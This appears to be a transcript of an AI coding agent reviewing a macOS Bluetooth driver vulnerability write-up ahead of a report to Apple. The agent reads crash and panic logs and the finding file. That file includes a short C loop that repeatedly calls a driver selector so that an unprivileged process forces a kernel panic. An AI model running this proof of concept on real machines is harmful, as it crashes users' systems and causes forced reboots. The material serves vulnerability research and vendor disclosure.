OpenAI Codex v0.114.0 (research preview)
--------
workdir: /Users/dmaynor/code/apple-vuln-research
model: gpt-5.4
provider: openai
approval: never
sandbox: read-only
reasoning effort: none
reasoning summaries: none
session id: 019cf2a3-075a-7511-be17-79069df244ce
--------
user
You are reviewing an Apple Silicon vulnerability finding for a security research campaign. For this finding, answer:
1. Is the severity rating correct? If not, what should it be and why?
2. Is the PoC sufficient for a vendor (Apple) report? What's missing?
3. What is missing from the analysis?
4. Would you report this to Apple? Why or why not?
Be specific and actionable. Keep response under 500 words.

FINDING:
# Finding: AppleSunriseBluetooth DEXT Crash → Kernel Panic (DoS)

**Date:** 2026-03-12
**Severity:** HIGH (unprivileged denial of service → kernel panic)
**Target:** MacBook Neo (A18 Pro / t8140), macOS 26 Tahoe (25D2140)
**Component:** com.apple.AppleSunriseBluetooth DriverKit extension (MediaTek MT7932)

---

## Summary

The autonomous research loop's Phase 6.1 (BT UserClient Active Probing) caused the
AppleSunriseBluetooth DriverKit extension to crash repeatedly via SIGABRT (abort() called).
After exceeding the crash threshold, the kernel panicked with:

```
panic(cpu 1): Driver IOUserServer(com.apple.AppleSunriseBluetooth-0x100003c40) has crashed too many times
@IOUserServer.cpp:4295
```

This represents an **unprivileged denial-of-service** — the BT DEXT has
`allow-any-userclient-access=true`, meaning any process can open UserClients and
trigger this crash chain without entitlements.

## Timeline

1. **18:21:24** — First BT DEXT crash (com.apple.AppleSunriseBluetooth-2026-03-12-182124.ips)
2. **18:23:57** — Second BT DEXT crash (com.apple.AppleSunriseBluetooth-2026-03-12-182357.ips)
3. **19:36:31** — Kernel panic after too many DEXT restarts (panic-full-2026-03-12-193631.0002.panic)

## Technical Details

### DEXT Crash
- **Exception:** EXC_CRASH / SIGABRT
- **Cause:** `abort() called` (libsystem_c.dylib)
- **Process:** pid 64351/64696, running as uid 270 (_driverkit)
- **Binary:** /System/Library/DriverExtensions/com.apple.AppleSunriseBluetooth.dext/com.apple.AppleSunriseBluetooth
- **Slice UUID:** 0211d443-f6e0-3fc7-a4b3-d0c8cd8306a9

### Kernel Panic
- **Trigger:** IOUserServer crash count exceeded threshold (IOUserServer.cpp:4295)
- **Panicked task:** pid 64696: com.apple.AppleSunriseBluetooth
- **Panicked thread:** tid 1771224
- **CPU:** Core 1 (E-core, EACC0 cluster)

### Access Requirements
- **Entitlements needed:** NONE (`allow-any-userclient-access=true` in IOKit personality)
- **Sandbox:** Not blocked (any sandboxed app can reach IOKit)
- **Root required:** No

## Security Implications

1. **Unprivileged kernel panic** — Any app (including sandboxed App Store apps) can crash
   the BT DEXT enough times to trigger a kernel panic and force reboot.

2. **Persistent DoS** — If an app crashes BT on launch, it could cause a boot loop
   (BT DEXT loads at boot, app relaunches after reboot).

3. **First MediaTek driver in Mac** — This is new, less-reviewed code with zero prior
   CVE history on macOS. The `test-driver` entitlement in production and lack of
   `hardened-process` further indicate immaturity.

4. **Cross-platform note** — iPhone 16 Pro uses Broadcom, NOT MediaTek for BT.
   This specific bug is Mac-only. However, the IOUserServer crash-count-to-panic
   mechanism is shared — any DEXT with permissive access could have the same pattern.

## Artifacts

- `artifacts/bt-crash-panic/panic-full-2026-03-12-193631.0002.panic` — Full kernel panic log
- `artifacts/bt-crash-panic/com.apple.AppleSunriseBluetooth-2026-03-12-182124.ips` — First DEXT crash
- `artifacts/bt-crash-panic/com.apple.AppleSunriseBluetooth-2026-03-12-182357.ips` — Second DEXT crash

## Reproduction

The crash was triggered by Phase 6.1 of the research loop probing BT UserClient selectors.
Exact selector and input that caused the abort() needs to be isolated — the loop was testing
all 11 selectors with various inputs.

## Update: 2026-03-13

A second kernel panic was triggered during Phase 7.1 BT IPC probing (ACL/SCO/ISO channels).
All crash vectors, root causes, reproduction steps, cross-platform analysis, and Ghidra RE
confirmation are documented in:

**→ [bt-dext-kernel-panic-comprehensive.md](bt-dext-kernel-panic-comprehensive.md)**

Active BT probing has been blocked in the research loop to prevent further kernel panics.
All remaining BT research uses static analysis (Ghidra RE) only.

## Classification

- **Bug type:** Denial of Service — unprivileged kernel panic from userspace
- **Root causes:** (1) NULL deref in hci_ipc_send_frame, (2) Assertion failure in SendImage, (3) Permissive access model
- **Exploitability:** Trivially reproducible — 10 lines of C, no privileges
- **Impact:** Full system crash, forced reboot, boot loop potential
- **CVSS estimate:** 7.5 (High) — AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H
- **Affected:** MacBook Neo (Mac17,5) with MediaTek MT7932 BT, macOS 26
- **Not affected:** M5 Air (Apple Centauri), iPhones (Broadcom), older Macs (Broadcom)
- **Kernel panics:** 2 confirmed (2026-03-12 19:36, 2026-03-13 12:30)
mcp startup: no servers
codex
Reviewing the finding as a vendor-report candidate. I’m checking the referenced write-up and artifacts to verify whether the stated severity and evidence support the conclusions.
exec
/bin/zsh -lc "sed -n '1,240p' bt-dext-kernel-panic-comprehensive.md" in /Users/dmaynor/code/apple-vuln-research exited 1 in 0ms:
sed: bt-dext-kernel-panic-comprehensive.md: No such file or directory
exec
/bin/zsh -lc "rg --files . | rg 'bt-dext-kernel-panic-comprehensive.md|artifacts/bt-crash-panic|AGENTS.md"'$'"'" in /Users/dmaynor/code/apple-vuln-research succeeded in 180ms:
./findings/hw/bt-dext-kernel-panic-comprehensive.md
./artifacts/bt-crash-panic/com.apple.AppleSunriseBluetooth-2026-03-12-182124.ips
./artifacts/bt-crash-panic/com.apple.AppleSunriseBluetooth-2026-03-12-182357.ips
./artifacts/bt-crash-panic/panic-full-2026-03-13-123008.0002.panic
./artifacts/bt-crash-panic/com.apple.AppleSunriseBluetooth-2026-03-12-194946.ips
./artifacts/bt-crash-panic/panic-full-2026-03-12-193631.0002.panic
codex
The comprehensive note exists under `findings/hw/`. I’m reading that now to see whether the claimed root causes and “10 lines of C” reproduction are actually demonstrated, because that determines both severity confidence and reportability.
exec
/bin/zsh -lc "sed -n '1,260p' findings/hw/bt-dext-kernel-panic-comprehensive.md" in /Users/dmaynor/code/apple-vuln-researchexec
/bin/zsh -lc "sed -n '1,220p' artifacts/bt-crash-panic/com.apple.AppleSunriseBluetooth-2026-03-12-182124.ips" in /Users/dmaynor/code/apple-vuln-research succeeded in 0ms:
# Finding: AppleSunriseBluetooth Unprivileged Kernel Panic (Comprehensive)

**Date:** 2026-03-13 (updated from 2026-03-12 initial discovery)
**Severity:** HIGH — unprivileged denial of service → kernel panic → forced reboot
**Target:** MacBook Neo (Mac17,5) — Apple A18 Pro (t8140), macOS 26 Tahoe (25D2140)
**Component:** com.apple.AppleSunriseBluetooth DriverKit extension (MediaTek MT7932)

---

## Executive Summary

An unprivileged process with **zero entitlements** can trigger a full kernel panic on macOS by
repeatedly crashing the AppleSunriseBluetooth DriverKit extension. The DEXT has
`allow-any-userclient-access=true`, meaning any app — including sandboxed App Store apps —
can open UserClients and send commands that crash the driver. After 3-5 crashes, the kernel's
IOUserServer watchdog panics the system at `IOUserServer.cpp:4295`.

**This has been confirmed with 2 independent kernel panics** on the same machine, triggered
by the autonomous research loop during BT UserClient probing.

 succeeded in 0ms:
{"app_name":"com.apple.AppleSunriseBluetooth","timestamp":"2026-03-12 18:21:24.00 -0400","app_version":"1.0","slice_uuid":"0211d443-f6e0-3fc7-a4b3-d0c8cd8306a9","build_version":"1","platform":10,"bundleID":"com.apple.AppleSunriseBluetooth","share_with_app_devs":0,"is_first_party":1,"bug_type":"309","os_version":"macOS 26.3.2 (25D2140)","roots_installed":0,"name":"com.apple.AppleSunriseBluetooth","incident_id":"D766362F-1464-4B8A-B9A3-A28B953D0355"}
{
  "uptime" : 31000,
  "procRole" : "Default",
  "version" : 2,
  "userID" : 270,
  "deployVersion" : 210,
  "modelCode" : "Mac17,5",
  "coalitionID" : 445,
  "osVersion" : {
    "train" : "macOS 26.3.2",
    "build" : "25D2140",
    "releaseType" : "User"
  },
  "captureTime" : "2026-03-12 18:21:24.1430 -0400",
  "codeSigningMonitor" : 2,
  "incident" : "D766362F-1464-4B8A-B9A3-A28B953D0355",
  "pid" : 504,
  "translated" : false,
  "cpuType" : "ARM-64",
exec
/bin/zsh -lc "sed -n '1,220p' artifacts/bt-crash-panic/panic-full-2026-03-12-193631.0002.panic" in /Users/dmaynor/code/apple-vuln-research succeeded in 0ms:
{"bug_type":"210","timestamp":"2026-03-12 19:36:31.00 -0400","os_version":"macOS 26.3.2 (25D2140)","roots_installed":0,"incident_id":"BFDBCADD-5A5F-4E75-812B-FDCB3851B27D"}
{
  "crashReporterKey" : "D1DE7106-500D-6671-5ABC-1137BFE8FCE7",
  "panicProcessingFlags" : "0x0",
  "product" : "Mac17,5",
  "kernel" : "Darwin Kernel Version 25.3.0: Wed Jan 28 20:56:11 PST 2026; root:xnu-12377.91.3~2\/RELEASE_ARM64_T8140",
  "socRevision" : "11",
  "panicString" : "panic(cpu 1 caller 0xfffffe0051ca7210): Driver IOUserServer(com.apple.AppleSunriseBluetooth-0x100003c40) has crashed too many times\n @IOUserServer.cpp:4295\nDebugger message: panic\nMemory ID: 0x6\nOS release type: User\nOS version: 25D2140\nKernel version: Darwin Kernel Version 25.3.0: Wed Jan 28 20:56:11 PST 2026; root:xnu-12377.91.3~2\/RELEASE_ARM64_T8140\nExclaves boot status: BOOTED_EXCLAVEKIT\nFileset Kernelcache UUID: 2F37C30D6B71BB9D82CBFA94C7F2EBE3\nKernel UUID: 8365D670-A6E0-35E6-99D4-276540517BD3\nBoot session UUID: BFDBCADD-5A5F-4E75-812B-FDCB3851B27D\niBoot version: iBoot-13822.81.10\niBoot Stage 2 version: iBoot-13822.81.10\nsecure boot?: YES\nroots installed: 0\nPaniclog version: 15\nDebug Header address: 0xfffffe002fcf9000\nDebug Header entry count: 3\nTXM load address: 0xfffffe003fc60000\nTXM UUID: FC4B4161-29AA-3A66-8A86-5211332F59FB\nDebug Header kernelcache load address: 0xfffffe004fc60000\nDebug Header kernelcache UUID: 2F37C30D-6B71-BB9D-82CB-FA94C7F2EBE3\nSPTM load address: 0xfffffe002fc60000\nSPTM UUID: F3BD337B-9577-3EA2-BDE0-200B34B75F5A\nKernelCache slide: 0x0000000048c5c000\nKernelCache base:  0xfffffe004fc60000\nKernel slide:      0x0000000048c64000\nKernel text base:  0xfffffe004fc68000\nKernel text exec slide: 0x000000004a3c0000\nKernel text exec base:  0xfffffe00513c4000\nmach_absolute_time: 0xb23964f63d\nEpoch Time:        sec       usec\n  Boot    : 0x69b2c06a 0x0007f436\n  Sleep   : 0x69b2ceb0 0x0004a487\n  Wake    : 0x69b2cebf 0x0008673d\n  Calendar: 0x69b33d9d 0x000643fc\n\nZone info:\n  Zone map: 0xfffffe1116000000 - 0xfffffe3716000000\n  . VM    : 0xfffffe1116000000 - 0xfffffe16e2000000\n  . RO    : 0xfffffe16e2000000 - 0xfffffe197c000000\n  . GEN0  : 0xfffffe197c000000 - 0xfffffe1f48000000\n  . GEN1  : 0xfffffe1f48000000 - 0xfffffe2514000000\n  . GEN2  : 0xfffffe2514000000 - 0xfffffe2ae0000000\n  . GEN3  : 0xfffffe2ae0000000 - 0xfffffe30ac000000\n  . DATA  : 0xfffffe30ac000000 - 0xfffffe3716000000\n  Metadata: 0xfffffe5e1e010000 - 0xfffffe5e27810000\n  Bitmaps : 0xfffffe5e27810000 - 0xfffffe5e28e0c000\n  Extra   : 0 - 0\n\nCORE 0 [EACC0] recently retired instr at 0x0000000000000000\nCORE 1 [EACC0] recently retired instr at 0x0000000000000000\nCORE 2 [EACC0] recently retired instr at 0x0000000000000000\nCORE 3 [EACC0] recently retired instr at 0x0000000000000000\nCORE 4 [PACC1] recently retired instr at 0x0000000000000000\nCORE 5 [PACC1] recently retired instr at 0x0000000000000000\nTPIDRx_ELy = {1: 0xfffffe2fab0c6b50  0: 0x0000000000000001  0ro: 0x000000016d6c70e0 }\nCORE 0: PC=0x0000000107331570, LR=0x00000001073191e4, FP=0x000000016ae86200\nCORE 1 is the one that panicked. Check the full backtrace for details.\nCORE 2: PC=0xfffffe00513c7e98, LR=0x000000018715cb4c, FP=0xfffffeac374eff20\nCORE 3: PC=0xfffffe00515b7c28, LR=0xfffffe00515b7c24, FP=0xfffffeac362e3e60\nCORE 4: PC=0xfffffe005147cfb0, LR=0xfffffe005147cfb0, FP=0xfffffeac373f3ed0\nCORE 5: PC=0xfffffe005147cfb0, LR=0xfffffe005147cfb0, FP=0xfffffeac37b33ed0\nCompressor Info: 8% of compressed pages limit (OK) and 5% of segments limit (OK) with 2 swapfiles and OK swap space\nPanicked task 0xfffffe1f4cc8aaf0: 381 pages, 4 threads: pid 64696: com.apple.AppleSunriseBluetooth\nPanicked thread: 0xfffffe2fab0c6b50, backtrace: 0xfffffeac36037330, tid: 1771224\n\t\t  lr: 0xfffffe0051417b8c  fp: 0xfffffeac360373d0\n\t\t  lr: 0xfffffe00515b3bd4  fp: 0xfffffeac36037440\n\t\t  lr: 0xfffffe00515b1e0c  fp: 0xfffffeac36037500\n\t\t  lr: 0xfffffe00513c7e38  fp: 0xfffffeac36037510\n\t\t  lr: 0xfffffe0051417ed4  fp: 0xfffffeac360378b0\n\t\t  lr: 0xfffffe00514174d8  fp: 0xfffffeac36037a80\n\t\t  lr: 0xfffffe0051d469b0  fp: 0xfffffeac36037aa0\n\t\t  lr: 0xfffffe0051ca7210  fp: 0xfffffeac36037b50\n\t\t  lr: 0xfffffe0051c85d44  fp: 0xfffffeac36037bd0\n\t\t  lr: 0xfffffe0051492cf0  fp: 0xfffffeac36037c20\n\t\t  lr: 0xfffffe00519c0368  fp: 0xfffffeac36037d60\n\t\t  lr: 0xfffffe00519bfdc4  fp: 0xfffffeac36037de0\n\t\t  lr: 0xfffffe00519e826c  fp: 0xfffffeac36037e50\n\t\t  lr: 0xfffffe00519e8790  fp: 0xfffffeac36037eb0\n\t\t  lr: 0xfffffe005140d76c  fp: 0xfffffeac36037f10\n\t\t  lr: 0xfffffe00513c854c  fp: 0xfffffeac36037f20\n\t\t  lr: 0xfffffe00513c7e38  fp: 0x0000000000000000\n\n\nlast started kext at 186430246758: com.apple.iokit.SCSITaskUserClient\t541.40.1 (addr 0xfffffe00505ba140, size 2206)\nloaded kexts:\ncom.apple.iokit.SCSITaskUserClient\t541.40.1\ncom.apple.driver.AppleUSBMassStorageInterfaceNub\t557\ncom.apple.filesystems.autofs\t3.0\ncom.apple.driver.AppleTopCaseHIDEventDriver\t9430.1\ncom.apple.driver.AppleBiometricServices\t1\ncom.apple.driver.CoreKDL\t1\ncom.apple.driver.AppleEmbeddedLightSensor\t1.0.0d1\ncom.apple.driver.AppleMAX98360Amp\t930.11\ncom.apple.driver.DiskImages.ReadWriteDiskImage\t493.0.0\ncom.apple.driver.DiskImages.UDIFDiskImage\t493.0.0\ncom.apple.driver.DiskImages.RAMBackingStore\t493.0.0\ncom.apple.driver.DiskImages.FileBackingStore\t493.0.0\ncom.apple.driver.SEPHibernation\t1\ncom.apple.driver.AppleFileSystemDriver\t3.0.1\ncom.apple.nke.l2tp\t1.9\ncom.apple.filesystems.tmpfs\t1\ncom.apple.driver.AppleSmartBatteryManager\t161.0.0\ncom.apple.filesystems.nfs\t1\ncom.apple.filesystems.lifs\t1\ncom.apple.filesystems.apfs\t2632.80.1\ncom.apple.IOTextEncryptionFamily\t1.0.0\ncom.apple.filesystems.hfs.kext\t704.60.4\ncom.apple.security.BootPolicy\t1\ncom.apple.BootCache\t40\ncom.apple.AppleFSCompression.AppleFSCompressionTypeZlib\t1.0.0\ncom.apple.AppleFSCompression.AppleFSCompressionTypeDataless\t1.0.0d1\ncom.apple.driver.AppleSmartIO2\t1\ncom.apple.ExclaveKextClient\t1.0.0\ncom.apple.driver.ApplePMP\t1\ncom.apple.driver.ApplePMPFirmware\t1\ncom.apple.EXBrightKext\t1.0.0\ncom.apple.driver.AppleCS42L83Audio\t930.11\ncom.apple.driver.AppleDockConnect\t1\ncom.apple.driver.AppleT8030SOCTuner\t1\ncom.apple.driver.AppleT8140CLPC\t1\ncom.apple.driver.AppleS8000DWI\t1.0.0d1\ncom.apple.driver.AppleInterruptControllerV3\t1.0.0d1\ncom.apple.driver.AppleT8140PMGR\t1\ncom.apple.driver.AppleS5L8960XNCO\t1\ncom.apple.driver.AppleS8000AES\t1\ncom.apple.driver.AppleQSPIMC\t1\ncom.apple.driver.AppleSPIMC\t1\ncom.apple.driver.AppleProcessorTrace\t1.0.0\ncom.apple.driver.AppleS5L8940XI2C\t1.0.0d2\ncom.apple.driver.AppleSecureRepair\t1.0.0\ncom.apple.driver.AudioDMAController-T8140\t530.10\ncom.apple.AGXG17P\t345.20.4\ncom.apple.driver.AppleProResHW\t526.5\ncom.apple.driver.AppleAVD\t908\ncom.apple.driver.AppleAVE2\t905.29.1\ncom.apple.driver.AppleJPEGDriver\t7.7.2\ncom.apple.driver.EXDisplayPipeH17P\t1.0.0\ncom.apple.driver.AppleSerialShim\t1\ncom.apple.driver.AppleMobileDispH17P-DCP\t140.0\ncom.apple.driver.AppleT8110DART\t1\ncom.apple.driver.AppleEventLogHandler\t1\ncom.apple.driver.AppleS5L8920XPWM\t1.0.0d1\ncom.apple.driver.AppleSamsungSerial\t1.0.0d1\ncom.apple.driver.AppleT8140MCC\t1\ncom.apple.driver.AppleT8140\t1\ncom.apple.driver.AppleM68Buttons\t1.0.0d1\ncom.apple.iokit.IOUserEthernet\t1.0.1\ncom.apple.driver.usb.AppleUSBUserHCI\t1\ncom.apple.iokit.IOKitRegistryCompatibility\t1\ncom.apple.iokit.EndpointSecurity\t1\ncom.apple.driver.AppleSunrise\t1\ncom.apple.driver.AppleDiskImages2\t514.80.3\ncom.apple.AppleSystemPolicy\t2.0.0\ncom.apple.kec.InvalidateHmac\t1\ncom.apple.kec.AppleEncryptedArchive\t1\ncom.apple.driver.usb.cdc\t5.0.0\ncom.apple.driver.usb.networking\t5.0.0\ncom.apple.driver.AppleUSBAudio\t830.32\ncom.apple.iokit.IOAudioFamily\t700.2\ncom.apple.driver.AppleUVDMDriver\t1.0.0\ncom.apple.driver.AppleUVDM\t1.0.0\ncom.apple.driver.driverkit.serial\t6.0.0\ncom.apple.iokit.IOAVBFamily\t1400.10\ncom.apple.driver.AppleMultitouchDriver\t9430.5\ncom.apple.driver.AppleHIDKeyboard\t9410.2\ncom.apple.driver.AppleMesaSEPDriver\t100.99\ncom.apple.iokit.IOBiometricFamily\t1\ncom.apple.driver.IOPAudioIsolatedIOBufferDevice\t300.21\ncom.apple.driver.IOPAudioLPMicDevice\t300.21\ncom.apple.driver.IOPAudioClientManagerDevice\t300.21\ncom.apple.driver.AppleIOPADMAStream\t300.8\ncom.apple.driver.IOPAudioVoiceTriggerDevice\t500.14\ncom.apple.driver.AOPAudio2\t300.4\ncom.apple.driver.DiskImages.KernelBacked\t493.0.0\ncom.apple.driver.AppleXsanScheme\t3\ncom.apple.driver.AppleSEPHDCPManager\t1.0.1\ncom.apple.driver.AppleTrustedAccessory\t1\ncom.apple.iokit.AppleSEPGenericTransfer\t1\ncom.apple.driver.AppleBTM\t1.0.1\ncom.apple.nke.ppp\t1.9\ncom.apple.driver.AppleAuthCP\t1.0.0\ncom.apple.driver.AppleBSDKextStarter\t3\ncom.apple.kext.triggers\t1.0\ncom.apple.driver.usb.AppleUSBHostPacketFilter\t1.0\ncom.apple.driver.IOHIDPowerSource\t1\ncom.apple.driver.AppleCallbackPowerSource\t1\ncom.apple.filesystems.hfs.encodings.kext\t1\ncom.apple.driver.AppleSyntheticGameController\t13.3.1\ncom.apple.plugin.IOgPTPPlugin\t1420.2\ncom.apple.driver.AppleEpochManager\t1\ncom.apple.driver.AppleDCPDPTXProxy\t1.0.0\ncom.apple.driver.DCPDPFamilyProxy\t1\ncom.apple.driver.AppleSSE\t1.0\ncom.apple.driver.AppleDiagnosticDataAccessReadOnly\t1.0.0\ncom.apple.driver.AppleStockholmControl\t1.0.0\ncom.apple.driver.AppleHIDTransportFIFO\t9420.1\ncom.apple.driver.AppleHIDTransportSCMCommon\t9420.1\ncom.apple.driver.AppleHIDTransport\t9420.1\ncom.apple.driver.AppleSPU\t1\ncom.apple.driver.AppleInputDeviceSupport\t9420.1\ncom.apple.iokit.IONVMeFamily\t2.1.0\ncom.apple.driver.AppleNANDConfigAccess\t1.0.0\ncom.apple.AGXFirmwareKextG17PRTBuddy\t1\ncom.apple.AGXFirmwareKextRTBuddy64\t345.20.4\ncom.apple.EXBrightCalibrationConsumer\t1.0.0\ncom.apple.driver.AppleT8140PCIe\t1\ncom.apple.driver.AppleCSEmbeddedAudio\t930.11\ncom.apple.driver.AppleEmbeddedAudio\t930.11\ncom.apple.iokit.AppleARMIISAudio\t520.2\ncom.apple.driver.AppleMobileApNonce\t1\ncom.apple.driver.AppleSPMIPMU\t1.0.1\ncom.apple.driver.AppleDialogPMU\t1.0.1\ncom.apple.driver.AppleHPM\t3.4.4\ncom.apple.driver.ApplePPMCPMS\t3.0\ncom.apple.driver.ApplePMGR\t1\ncom.apple.driver.AppleT6020PCIePIODMA\t1\ncom.apple.driver.AppleT8130TypeCPhy\t1\ncom.apple.driver.AppleDockChannel\t1\ncom.apple.driver.XSPMI\t1.0\ncom.apple.driver.AppleSPMI\t1.0.1\ncom.apple.driver.AppleUSBXDCIARM\t1.0\ncom.apple.driver.AppleUSBXDCI\t1.0\ncom.apple.iokit.IOUSBDeviceFamily\t2.0.0\ncom.apple.driver.usb.AppleSynopsysUSBXHCI\t1\ncom.apple.driver.usb.AppleUSBXHCI\t1.2\ncom.apple.driver.AppleEmbeddedUSBHost\t1\ncom.apple.driver.usb.AppleUSBHub\t1.2\ncom.apple.driver.usb.AppleUSBHostCompositeDevice\t1.2\ncom.apple.driver.ExclaveSEPManagerProxy\t1\ncom.apple.driver.AppleGPIOICController\t1.0.2\ncom.apple.driver.IISAudioIsolatedStreamECProxy\t520.2\ncom.apple.driver.DMAChannelProxy\t530.10\ncom.apple.driver.AudioSharedDARTMapperProxy\t300.59\ncom.apple.driver.ExclavesAudioKext\t300.59\ncom.apple.driver.AudioDMAFamily\t530.10\ncom.apple.driver.AudioDMACLLTEscalationDetector-Stub\t530.10\ncom.apple.iokit.IOPAudioDriverFamily\t300.4\ncom.apple.driver.AppleEmbeddedAudioLibs\t500.4\ncom.apple.iokit.IOGPUFamily\t129.3.2\ncom.apple.driver.AppleH16CameraInterface\t5.311\ncom.apple.driver.DCPAVFamilyProxy\t1\ncom.apple.iokit.IOMobileGraphicsFamily-DCP\t343.0.0\ncom.apple.driver.AppleDCP\t1\ncom.apple.driver.AppleFirmwareKit\t1\ncom.apple.driver.AppleFirmwareUpdateKext\t1\ncom.apple.iokit.IOMobileGraphicsFamily\t343.0.0\ncom.apple.driver.AppleM2ScalerCSCDriver\t265.0.0\ncom.apple.driver.AppleDisplayCrossbar\t1.0.0\ncom.apple.iokit.IOThunderboltFamily\t9.3.3\ncom.apple.iokit.IODisplayPortFamily\t1.0.0\ncom.apple.driver.AppleTypeCPhy\t1\ncom.apple.driver.AppleRSMDevice\t1\ncom.apple.driver.ApplePTD\t1.0.0\ncom.apple.driver.AppleSART\t1\ncom.apple.driver.SecureRTBuddyProxy\t1.0.0\ncom.apple.driver.AppleA7IOP-ASCWrap-v6\t1.0.2\ncom.apple.driver.AppleARMWatchdogTimer\t1\ncom.apple.driver.AppleEverestErrorHandler\t1\ncom.apple.iokit.IOTimeSyncFamily\t1420.2\ncom.apple.driver.DiskImages\t493.0.0\ncom.apple.iokit.IOGraphicsFamily\t599\ncom.apple.iokit.IOBluetoothFamily\t9.0.0\ncom.apple.driver.AppleUIO\t1\ncom.apple.driver.AppleT8140ANEHAL\t9.300.3\ncom.apple.driver.corecapture\t1.0.4\ncom.apple.driver.AppleEmbeddedPCIE\t1\ncom.apple.driver.ApplePIODMA\t1\ncom.apple.driver.AppleSEPKeyStore\t2\ncom.apple.driver.AppleUSBTDM\t557\ncom.apple.iokit.IOUSBMassStorageDriver\t272.80.3\ncom.apple.iokit.IOPCIFamily\t2.9\ncom.apple.iokit.IOUSBHostFamily\t1.2\ncom.apple.iokit.IOPortFamily\t1.0\ncom.apple.driver.AppleUSBHostMergeProperties\t1.2\ncom.apple.driver.usb.AppleUSBCommon\t1.0\ncom.apple.driver.AppleSMC\t3.1.9\ncom.apple.driver.AppleEmbeddedTempSensor\t1.0.0\ncom.apple.driver.AppleARMPMU\t1.0\ncom.apple.iokit.IOAccessoryManager\t1.0.0\ncom.apple.driver.AppleOnboardSerial\t1.0\ncom.apple.iokit.IOSerialFamily\t11\ncom.apple.iokit.IOSCSIBlockCommandsDevice\t541.40.1\ncom.apple.iokit.IOSCSIArchitectureModelFamily\t541.40.1\ncom.apple.driver.AppleRSMChannel\t1\ncom.apple.iokit.IORSMFamily\t1\ncom.apple.driver.AppleLockdownMode\t1\ncom.apple.driver.AppleIPAppender\t1.0\ncom.apple.iokit.IOSkywalkFamily\t1.0\ncom.apple.driver.mDNSOffloadUserClient\t1.0.1b8\ncom.apple.iokit.IONetworkingFamily\t3.4\ncom.apple.driver.AppleH16ANEInterface\t9.300.0\ncom.apple.driver.RTBuddy\t1.0.0\ncom.apple.driver.AppleFDEKeyStore\t28.30\ncom.apple.driver.AppleEffaceableStorage\t1.0\ncom.apple.driver.AppleCredentialManager\t1.0\ncom.apple.driver.AppleSEPManager\t1.0.1\ncom.apple.driver.IODARTFamily\t1\ncom.apple.driver.AppleA7IOP\t1.0.2\ncom.apple.driver.IOSlaveProcessor\t1\ncom.apple.driver.AppleBiometricSensor\t2\ncom.apple.iokit.IOHIDFamily\t2.0.0\ncom.apple.AUC\t1.0\ncom.apple.iokit.IOSurface\t393.3.2\ncom.apple.iokit.IOAVFamily\t1.0.0\ncom.apple.iokit.IOHDCPFamily\t1.0.0\ncom.apple.iokit.IOCECFamily\t1\ncom.apple.iokit.IOAudio2Family\t1.0\ncom.apple.driver.AppleIISController\t500.2\ncom.apple.driver.AppleAudioClockLibs\t500.4\ncom.apple.driver.FairPlayIOKit\t72.14.0\ncom.apple.driver.AppleARMPlatform\t1.0.2\ncom.apple.iokit.IOSlowAdaptiveClockingFamily\t1.0.0\ncom.apple.iokit.IOReportFamily\t47\ncom.apple.security.quarantine\t4\ncom.apple.security.sandbox\t300.0\ncom.apple.iokit.IOStorageFamily\t2.1\ncom.apple.kext.AppleMatch\t1.0.0d1\ncom.apple.driver.AppleMobileFileIntegrity\t1.0.5\ncom.apple.iokit.CoreAnalyticsFamily\t1\ncom.apple.security.AppleImage4\t7.0.0\ncom.apple.kext.CoreTrust\t1\ncom.apple.iokit.IOCryptoAcceleratorFamily\t1.0.1\ncom.apple.kec.pthread\t1\ncom.apple.kec.XrtHostedXnu\t1\ncom.apple.kec.Libm\t1\ncom.apple.kec.Compression\t1.0\ncom.apple.kec.corecrypto\t26.0\n\n",
  "socId" : "8140",
  "date" : "2026-03-12 19:36:31.36 -0400",
  "panicFlags" : "0x802",
  "codeSigningMonitor" : 2,
  "incident" : "BFDBCADD-5A5F-4E75-812B-FDCB3851B27D",
  "build" : "macOS 26.3.2 (25D2140)",
  "bug_type" : "210",
  "roots_installed" : 0,
  "trmStatus" : 1,
  "otherString" : "** Exclaves panic stackshot not found\n\n** Stackshot Succeeded ** Bytes Traced 469188 (Uncompressed 1072048) **\n",
  "PanicLogUtilizationMetrics" : {"PercentUsed":30,"PanicRegionSizeInBytes":1605632,"UsedSizeInBytes":483144,"StackshotLengthInBytes":469188,"OtherLogLengthInBytes":111,"PanicLogLengthInBytes":13668},
  "developerMode" : 1,
codex
The raw logs confirm one concrete `SendImage` abort path and the subsequent IOUserServer panic. I’m checking whether the write-up actually isolates a deterministic trigger for each claimed vector, because Apple will care more about a single stable reproducer than a broad “probing loop caused it.”
exec
/bin/zsh -lc "sed -n '260,420p' findings/hw/bt-dext-kernel-panic-comprehensive.md" in /Users/dmaynor/code/apple-vuln-research succeeded in 0ms:
    for (int i = 0; i < 10; i++) {
        io_service_t svc = IOServiceGetMatchingService(
            kIOMainPortDefault,
            IOServiceMatching("AppleBluetoothModule"));
        if (!svc) { printf("BT service not found\n"); return 1; }

        io_connect_t conn;
        kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
        IOObjectRelease(svc);
        if (kr != KERN_SUCCESS) { printf("Open failed: 0x%x\n", kr); return 1; }

        // Trigger SendImage assertion crash (DEXT will SIGABRT)
        char data[16] = {0};
        IOConnectCallMethod(conn, 7, NULL, 0, data, sizeof(data), NULL, NULL, NULL, NULL);

        IOServiceClose(conn);
        printf("[%d] DEXT crashed, waiting for respawn...\n", i);
        sleep(2);  // Wait for IOUserServer to respawn the DEXT
    }
    // Machine will kernel panic before reaching this point
exec
/bin/zsh -lc 'rg -n "Minimal Reproduction|10 lines of C|selector|SendImage|hci_ipc_send_frame|NULL deref|allow-any-userclient-access|sandboxed" findings/hw/bt-dext-kernel-panic-comprehensive.md' in /Users/dmaynor/code/apple-vuln-research succeeded in 0ms:
14:`allow-any-userclient-access=true`, meaning any app — including sandboxed App Store apps —
27:all AppleSunriseBluetooth selectors (0-9) and IPC channels with various inputs.
32:| 18:21:24 | First DEXT crash — SIGABRT in SendImage handler (assertion failure) |
33:| 18:23:57 | Second DEXT crash — SIGABRT in SendImage handler (assertion failure) |
50:- Bug 1: HCI IPC write(empty) → NULL deref in `hci_ipc_send_frame` → SIGSEGV
51:- Bug 2: SendImage(any input) → `__assert_rtn` at SendImage+1064 → SIGABRT
127:    ↓ IOServiceOpen (no entitlements — allow-any-userclient-access=true)
129:    ↓ IOConnectCallMethod (write empty / SendImage any / ACL/SCO/ISO write)
148:- `OSData::getLength()` called on NULL at `hci_ipc_send_frame+76`
152:#### Vector 2: SendImage Assertion Failure
